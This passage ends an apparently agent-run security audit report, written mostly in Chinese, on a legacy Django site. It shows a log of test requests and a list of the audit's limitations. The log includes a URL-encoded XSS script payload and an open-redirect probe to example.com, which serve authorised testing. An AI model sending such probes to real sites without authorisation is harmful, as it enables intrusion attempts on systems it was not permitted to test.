| 16 | GET | `/wiki/post/13/` | 200 |  |
| 17 | GET | `/wiki/topic/14/` | 200 |  |
| 18 | GET | `/bbs/topic/19/` | 200 |  |
| 19 | GET | `/account/logout/?next=http://example.com/` | 302 | http://example.com/ |
| 20 | GET | `/wiki/topic/13/` | 200 |  |
| 21 | GET | `/ymedia/` | 200 |  |
| 22 | GET | `/nonexistent-page-xyz123/` | 404 |  |
| 23 | GET | `/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/` | 403 |  |
| 24 | GET | `/xmlrpc/` | 200 |  |
| 25 | GET | `/wiki/post/13/` | 200 |  |
| 26 | GET | `/account/logout/?next=http://example.com/` | 302 | http://example.com/ |
| 27 | GET | `/lab/time` | 200 |  |
| 28 | GET | `/wiki/topic/13/` | 200 |  |
| 29 | GET | `/lab/uploadsf` | 200 |  |

- 完整对话/工具参数与结果见 `trace.jsonl`；结构化发现见 `findings.json`；运行元数据见 `run.json`。

## 附录 B. 已知局限

- 仅做了源码静态审计与有限动态验证；未做权限组合、并发/竞态、第三方依赖 CVE 扫描与 fuzz。
- 目标代码基于已停止维护的 Django 1.x/Python 2，部分现代工具无法解析；Agent 对旧框架语义的判断可能存在错误，需人工核对。
- 报告中的严重性由模型给出，属于初步定级；实际风险需结合部署配置（DEBUG、WSGI 服务器、反向代理）确认。
- LLM 可能漏报或误报；规则线索与独立复核只能降低而不能消除该风险。
- PoC 验证使用了授权测试环境的临时账号与专用测试目录；详见 `poc_lab_results.json` 与附录 C。

